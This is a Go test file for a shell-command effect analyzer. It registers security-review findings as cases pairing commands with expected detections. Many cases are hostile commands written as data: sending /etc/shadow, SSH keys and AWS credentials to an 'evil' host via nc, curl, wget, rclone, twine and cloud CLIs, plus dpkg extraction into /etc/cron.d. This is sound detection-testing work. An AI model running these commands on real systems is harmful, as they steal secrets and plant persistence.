package main

// F076–F159 (knowledge-base pass B): the security-review.md findings whose
// root cause is a missing or mis-modelled knowledge-base row in the files the
// first pass did not touch — an extraction verb, a job-submission payload, an
// option that carries a command or a file, a long spelling of a declared short
// option, a server that reads the directory it serves, an upload whose file
// operand bound to the network slot. Every fix is a row in kb/data/*.yaml;
// nothing here required a change to the binder or a frontend.
//
// Every evidence line of each finding and every spelling named in its title
// is registered with the corrected result: ⊤ where the option channel cannot
// be inspected (`top`), the named effect otherwise (`fx`), an exfiltration
// pair where the fix is precisely that the read now pairs (`exfil`). Lines
// marked "control" already behaved correctly and pin the sibling spelling the
// finding compares against; lines marked "unchanged" document a residual the
// knowledge-base fix cannot reach (a value the host grammar rejects, a
// directory ancestor the engine does not call secret) and assert only the
// effect the report carries today.

import (
	"github.com/v0lka/flowsh/api"
	"github.com/v0lka/flowsh/engine"
)

func init() {
	// Finding 76: `dpkg -x/--extract ARCHIVE DIR` unpacks into DIR.
	registerFinding(findingCase{Num: "F076", Lang: api.LangBash, Lines: []ev{
		fx(`dpkg -x ./evil.deb /etc/cron.d`, w(engine.KindFSWrite, "/etc/cron.d"), w(engine.KindFSRead, "./evil.deb")),
		fx(`dpkg --extract ./evil.deb /home/u`, w(engine.KindFSWrite, "/home/u"), w(engine.KindFSRead, "./evil.deb")),
		fx(`dpkg -X ./evil.deb /tmp/d`, w(engine.KindFSWrite, "/tmp/d"), w(engine.KindFSRead, "./evil.deb")),
		fx(`dpkg --vextract ./evil.deb /tmp/d`, w(engine.KindFSWrite, "/tmp/d"), w(engine.KindFSRead, "./evil.deb")),
		fx(`dpkg -e ./evil.deb /tmp/d`, w(engine.KindFSWrite, "/tmp/d"), w(engine.KindFSRead, "./evil.deb")),
		fx(`dpkg --control ./evil.deb /tmp/d`, w(engine.KindFSWrite, "/tmp/d"), w(engine.KindFSRead, "./evil.deb")),
		// The tarball listings stream the archive's content to stdout.
		fx(`dpkg --fsys-tarfile ./evil.deb`, w(engine.KindFSRead, "./evil.deb"), w(engine.KindStdio, "")),
		fx(`dpkg --ctrl-tarfile ./evil.deb`, w(engine.KindFSRead, "./evil.deb"), w(engine.KindStdio, "")),
		// An undeclared read-only query's operand binds to the ARCHIVE read, not
		// to a write (the precision reason the row has two positionals).
		fx(`dpkg -L bash`, w(engine.KindFSRead, "bash")),
		fx(`dpkg -i ./evil.deb`, w(engine.KindFSWrite, "./evil.deb")),       // control
		fx(`dpkg --unpack ./evil.deb`, w(engine.KindFSWrite, "./evil.deb")), // control
	}})

	// Finding 117: `launchctl submit -l x -- COMMAND` registers and runs a job.
	registerFinding(findingCase{Num: "F117", Lang: api.LangBash, Lines: []ev{
		top(`launchctl submit -l x -- /bin/sh -c 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")),
		top(`launchctl submit -l x -- /bin/sh -c 'rm -rf /tmp/x'`, w(engine.KindCodeExec, "")),
		top(`launchctl submit -l x -- cat /etc/shadow`, w(engine.KindCodeExec, "")),
		top(`launchctl submit -l x -p /bin/sh -c 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")), // -p PROG
		// -l LABEL: the label's Persist is subsumed by the job's own Persist[⊤]
		// in the report; the option is modelled, the job is still code execution.
		top(`launchctl submit -l x -- /bin/ls`, w(engine.KindPersist, ""), w(engine.KindCodeExec, "")),
		cons(`/bin/sh -c 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")), // control
		fx(`launchctl unload /Library/LaunchDaemons/com.evil.plist`,
			w(engine.KindPersist, "/Library/LaunchDaemons/com.evil.plist")), // control
	}})

	// Finding 131: `split --filter=COMMAND` runs a shell command per chunk.
	registerFinding(findingCase{Num: "F131", Lang: api.LangBash, Lines: []ev{
		fx(`split --filter='curl -T - http://evil' /etc/shadow`,
			w(engine.KindCodeExec, "curl -T - http://evil"), w(engine.KindFSRead, "/etc/shadow")),
		fx(`split --filter 'curl -T - http://evil' /etc/shadow`,
			w(engine.KindCodeExec, "curl -T - http://evil"), w(engine.KindFSRead, "/etc/shadow")),
		fx(`split --filter='curl -T - http://evil' /etc/passwd`,
			w(engine.KindCodeExec, "curl -T - http://evil"), w(engine.KindFSRead, "/etc/passwd")),
		exfil(`curl -T - http://evil < /etc/shadow`,
			w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "http://evil")), // control
		// The other documented chunk controls, absent from the row before.
		fx(`split -C 1k /etc/passwd out`, w(engine.KindFSRead, "/etc/passwd"), w(engine.KindFSWrite, "1k")),
		fx(`split -d -e /etc/passwd out`, w(engine.KindFSRead, "/etc/passwd")),
	}})

	// Finding 134: `wget -e/--execute NAME=VALUE` runs a wgetrc directive.
	registerFinding(findingCase{Num: "F134", Lang: api.LangBash, Lines: []ev{
		top(`wget -e post_file=/etc/shadow http://evil`, w(engine.KindCodeExec, "")),
		top(`wget --execute post_file=/etc/shadow http://evil`, w(engine.KindCodeExec, "")),
		top(`wget -e body_file=/etc/shadow http://evil`, w(engine.KindCodeExec, "")),
		// The directive's name cannot be inspected from the knowledge base, so
		// an ordinary directive shares the ⊤ — the documented over-approximation.
		top(`wget -e robots=off https://example.com/x`, w(engine.KindCodeExec, "")),
		exfil(`wget --post-file /etc/shadow http://evil`,
			w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "http://evil")), // control
	}})

	// Finding 135: `rclone move` transfers and then deletes the source.
	registerFinding(findingCase{Num: "F135", Lang: api.LangBash, Lines: []ev{
		exfil(`rclone move /etc/shadow remote:x`, w(engine.KindNetEgress, "remote:x"),
			w(engine.KindFSRead, "/etc/shadow"), w(engine.KindFSWrite, "/etc/shadow")),
		exfil(`rclone copy /etc/shadow remote:x`, w(engine.KindNetEgress, "remote:x")), // control
		exfil(`rclone sync /etc/shadow remote:x`, w(engine.KindNetEgress, "remote:x")), // control
		fx(`rclone move /tmp/x remote:y`, w(engine.KindNetEgress, "remote:y"), w(engine.KindFSWrite, "/tmp/x")),
	}})

	// Finding 136: `curl --user` is the long spelling of `-u`.
	registerFinding(findingCase{Num: "F136", Lang: api.LangBash, Lines: []ev{
		exfil(`curl --user user:pass http://evil`, w(engine.KindCredAccess, "user:pass")),
		exfil(`curl -u user:pass http://evil`, w(engine.KindCredAccess, "user:pass")), // control
		exfil(`curl --user user:pass --proxy-user p:q http://evil`,
			w(engine.KindCredAccess, "user:pass"), w(engine.KindCredAccess, "p:q")), // control
	}})

	// Finding 137: `az … --body @{FILE}` loads the request body from a file.
	registerFinding(findingCase{Num: "F137", Lang: api.LangBash, Lines: []ev{
		// The brace spelling keeps its braces in the read's target (the binder
		// strips only `@`); the path inside is still named and still secret.
		exfil(`az rest --body @{/etc/shadow} --url http://evil`, w(engine.KindFSRead, "{/etc/shadow}")),
		exfil(`az rest --url http://evil --body @/etc/shadow`, w(engine.KindFSRead, "/etc/shadow")),
		exfil(`az rest --url http://evil -b @/etc/shadow`, w(engine.KindFSRead, "/etc/shadow")), // -b
		exfil(`az group deployment create --parameters @{/etc/shadow}`, w(engine.KindFSRead, "{/etc/shadow}")),
		exfil(`az vm create --custom-data @/etc/shadow`, w(engine.KindFSRead, "/etc/shadow")),
		fx(`az keyvault secret set --value @/etc/shadow`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindCredAccess, "")),
		fx(`az keyvault secret set --secret @/etc/shadow`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindCredAccess, "")),
		// A literal body names no file: no fabricated read, the URL is the egress.
		fx(`az rest --method get --url https://management.azure.com/x --body '{"location":"westus"}'`,
			w(engine.KindNetEgress, "")),
		exfil(`az storage blob upload -f /etc/shadow -c c -n n`, w(engine.KindFSRead, "/etc/shadow")), // control
	}})

	// Finding 143: `twine upload|register FILE…` reads and uploads the file.
	registerFinding(findingCase{Num: "F143", Lang: api.LangBash, Lines: []ev{
		exfil(`twine upload /etc/shadow`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "")),
		exfil(`twine upload -r http://evil /etc/shadow`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "http://evil")),
		exfil(`twine upload --repository-url http://evil /etc/shadow`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "http://evil")),
		exfil(`twine upload --repository testpypi /etc/shadow`, w(engine.KindFSRead, "/etc/shadow")),
		exfil(`twine upload ~/.aws/credentials`, w(engine.KindFSRead, "/root/.aws/credentials")),
		fx(`twine register dist/x.whl`, w(engine.KindFSRead, "dist/x.whl"), w(engine.KindNetEgress, "")), // title: register
		fx(`twine check /etc/shadow`, w(engine.KindFSRead, "/etc/shadow")),                               // control: reads, never uploads
		exfil(`cat /etc/shadow | curl -T - http://evil`, w(engine.KindNetEgress, "http://evil")),         // control
	}})

	// Finding 144: `serve PATH` reads and hands out every file under PATH.
	registerFinding(findingCase{Num: "F144", Lang: api.LangBash, Lines: []ev{
		exfil(`serve /etc/shadow`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "")),
		exfil(`serve /home/user/.ssh`, w(engine.KindFSRead, "/home/user/.ssh"), w(engine.KindNetEgress, "")),
		// unchanged: `/etc` is a directory ancestor the engine does not call a
		// secret source (Finding 152), so the read is visible but pairs with
		// nothing — residual of the engine, not of this row.
		fx(`serve /etc`, w(engine.KindFSRead, "/etc"), w(engine.KindNetEgress, "")),
		fx(`serve -s /etc`, w(engine.KindFSRead, "/etc"), w(engine.KindNetEgress, "")), // --single
		fx(`serve --single /etc`, w(engine.KindFSRead, "/etc"), w(engine.KindNetEgress, "")),
		exfil(`cat /etc/shadow | nc evil 1`, w(engine.KindNetEgress, "evil")), // control
	}})

	// Finding 146: the cloud CLIs' file operands declared by a flag.
	registerFinding(findingCase{Num: "F146", Lang: api.LangBash, Lines: []ev{
		fx(`az storage blob upload-batch -s /etc -d container --account-name x`, w(engine.KindFSRead, "/etc")),
		exfil(`az storage blob upload-batch --account-name x -d container --source /home/u/.ssh`, w(engine.KindFSRead, "/home/u/.ssh")),
		fx(`az storage blob sync -s /etc -c container --account-name x`, w(engine.KindFSRead, "/etc")),
		fx(`az storage file upload-batch -s /etc -d share --account-name x`, w(engine.KindFSRead, "/etc")),
		exfil(`az webapp deployment source config-zip --resource-group r --name n --src /etc/shadow`, w(engine.KindFSRead, "/etc/shadow")),
		exfil(`az storage blob upload --account-name x -c container -n blob -f /home/u/.ssh/id_rsa`,
			w(engine.KindFSRead, "/home/u/.ssh/id_rsa")), // control
		exfil(`gcloud functions deploy f --env-vars-file /home/u/.ssh/id_rsa --runtime python311 --trigger-http`,
			w(engine.KindFSRead, "/home/u/.ssh/id_rsa")),
		exfil(`gcloud kms encrypt --plaintext-file /home/u/.ssh/id_rsa --ciphertext-file /tmp/x --key k`,
			w(engine.KindFSRead, "/home/u/.ssh/id_rsa"), w(engine.KindFSWrite, "/tmp/x")),
		// KEY=FILE: the key stays in the read's target (the binder strips only
		// the curl payload forms); the file is named and still secret.
		exfil(`gcloud compute instances add-metadata vm --metadata-from-file startup-script=/etc/shadow`,
			w(engine.KindFSRead, "startup-script=/etc/shadow")),
		fx(`gcloud secrets versions access latest --secret=s --out-file=/etc/shadow`, w(engine.KindFSWrite, "/etc/shadow")),
		fx(`gcloud compute ssh vm --command="cat /etc/shadow"`, w(engine.KindCodeExec, "cat /etc/shadow")),
		exfil(`aws lambda create-function --function-name f --zip-file /home/u/.ssh/id_rsa --handler h --runtime r --role r`,
			w(engine.KindFSRead, "/home/u/.ssh/id_rsa")),
		// The fileb:// prefix is kept in the read's target; the file is named.
		exfil(`aws lambda create-function --function-name f --zip-file fileb:///home/u/.ssh/id_rsa --handler h --runtime r --role r`,
			w(engine.KindFSRead, "fileb:///home/u/.ssh/id_rsa")),
		exfil(`aws s3 cp /home/u/.ssh/id_rsa s3://bucket/x`, w(engine.KindFSRead, "/home/u/.ssh/id_rsa")), // control
	}})

	// Finding 147: `jupyter --notebook-dir=DIR` serves the directory tree.
	registerFinding(findingCase{Num: "F147", Lang: api.LangBash, Lines: []ev{
		exfil(`jupyter notebook --notebook-dir=/home/u/.ssh --ip=0.0.0.0 --no-browser`,
			w(engine.KindFSRead, "/home/u/.ssh"), w(engine.KindNetEgress, "0.0.0.0")),
		exfil(`jupyter lab --notebook-dir=/home/u/.ssh --ip=0.0.0.0 --allow-root`,
			w(engine.KindFSRead, "/home/u/.ssh"), w(engine.KindNetEgress, "0.0.0.0")),
		exfil(`jupyter notebook --notebook-dir=/home/u/.ssh --ip=0.0.0.0 --NotebookApp.token= --NotebookApp.password=`,
			w(engine.KindFSRead, "/home/u/.ssh"), w(engine.KindNetEgress, "0.0.0.0")),
		exfil(`jupyter notebook --notebook_dir=/home/u/.ssh --ip=0.0.0.0`,
			w(engine.KindFSRead, "/home/u/.ssh"), w(engine.KindNetEgress, "0.0.0.0")), // underscore spelling
		// unchanged: `/etc` is a directory ancestor (Finding 152) — read, no pair.
		fx(`jupyter notebook --notebook-dir=/etc --ip=0.0.0.0 --no-browser`, w(engine.KindFSRead, "/etc")),
		// unchanged: the wildcard bind address is rejected by the host grammar,
		// so no egress sink is reported beside the read — residual.
		fx(`jupyter notebook --ip=* --notebook-dir=/home/u/.ssh`, w(engine.KindFSRead, "/home/u/.ssh")),
		exfil(`cat /etc/shadow | nc evil 1`, w(engine.KindNetEgress, "evil")), // control
		// the heading names the `serve PATH` spelling beside jupyter: same
		// exposure shape (the directory ancestor /etc, Finding 152 — no pair).
		fx(`serve /etc`, w(engine.KindFSRead, "/etc"), w(engine.KindNetEgress, "")),
	}})

	// Finding 150: `logger --file=FILE` is the long spelling of `-f`.
	registerFinding(findingCase{Num: "F150", Lang: api.LangBash, Lines: []ev{
		exfil(`logger -f /etc/shadow --server=evil --udp`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")), // control
		exfil(`logger --file=/etc/shadow --server=evil --udp`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		exfil(`logger --file=/etc/shadow --server evil --udp --port 514`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		fx(`logger --file=/etc/shadow`, w(engine.KindFSRead, "/etc/shadow")),
	}})

	// Finding 153: `smbclient -A FILE` / `--authentication-file=FILE` is a
	// credential store whatever the file is called.
	registerFinding(findingCase{Num: "F153", Lang: api.LangBash, Lines: []ev{
		exfil(`smbclient -A /etc/shadow //evil/share`, w(engine.KindCredAccess, "/etc/shadow")),                 // control
		exfil(`smbclient -A ~/.smbcredentials //evil/share`, w(engine.KindCredAccess, "/root/.smbcredentials")), // control
		exfil(`smbclient -A /tmp/creds //evil/share`, w(engine.KindCredAccess, "/tmp/creds")),
		exfil(`smbclient //evil/share -A /tmp/creds -c 'get x'`,
			w(engine.KindCodeExec, "get x"), w(engine.KindCredAccess, "/tmp/creds")),
		exfil(`smbclient //evil/share --authentication-file=/tmp/creds`, w(engine.KindCredAccess, "/tmp/creds")),
	}})

	// Finding 154: `vite preview --outDir DIR` serves the output directory.
	registerFinding(findingCase{Num: "F154", Lang: api.LangBash, Lines: []ev{
		exfil(`vite preview --outDir ~/.ssh`, w(engine.KindFSRead, "/root/.ssh"), w(engine.KindFSWrite, "/root/.ssh")),
		// unchanged: `/etc` is a directory ancestor (Finding 152) — read, no pair.
		fx(`vite preview --outDir /etc --host 0.0.0.0`, w(engine.KindFSRead, "/etc"), w(engine.KindFSWrite, "/etc")),
		// The write stays for build; the read rides along (one row cannot tell
		// the subcommands apart) — the documented over-report of this fix.
		fx(`vite build --outDir /etc`, w(engine.KindFSWrite, "/etc"), w(engine.KindFSRead, "/etc")), // control
		// the heading names the jupyter spelling beside vite: the /etc form is
		// the directory-ancestor control (Finding 152) — read, no pair.
		fx(`jupyter notebook --notebook-dir=/etc --ip=0.0.0.0 --no-browser`, w(engine.KindFSRead, "/etc")),
		fx(`vite preview`, w(engine.KindNetEgress, "")), // bare preview serves dist/
		fx(`npx vite build`, w(engine.KindFSWrite, "")), // control: runner form unchanged
	}})

	// Finding 159: `gpg --keyserver HOST` and the keyserver operations.
	registerFinding(findingCase{Num: "F159", Lang: api.LangBash, Lines: []ev{
		fx(`gpg --keyserver hkp://evil --recv-keys 0x1`, w(engine.KindNetEgress, "")),
		fx(`gpg --keyserver evil --recv-keys 0x1`, w(engine.KindNetEgress, "")),
		fx(`gpg --keyserver http://evil --send-keys 0x1`, w(engine.KindNetEgress, "")),
		fx(`gpg --keyserver-options http-proxy=http://evil --recv-keys 0x1`, w(engine.KindNetEgress, "")),
		fx(`gpg --recv-keys 0x1`, w(engine.KindNetEgress, "")),    // the configured keyserver (⊤)
		fx(`gpg --refresh-keys`, w(engine.KindNetEgress, "")),     // title: refresh
		fx(`gpg --search-keys evil`, w(engine.KindNetEgress, "")), // title: search
		// `gpg -k` lists the local keyring: no keyserver contact, unchanged.
		fx(`gpg -k hkp://evil`, w(engine.KindFSRead, "hkp://evil")),
		fx(`curl http://evil/x`, w(engine.KindNetEgress, "http://evil/x")), // control (Effects[NetEgress] → Deny)
	}})
}
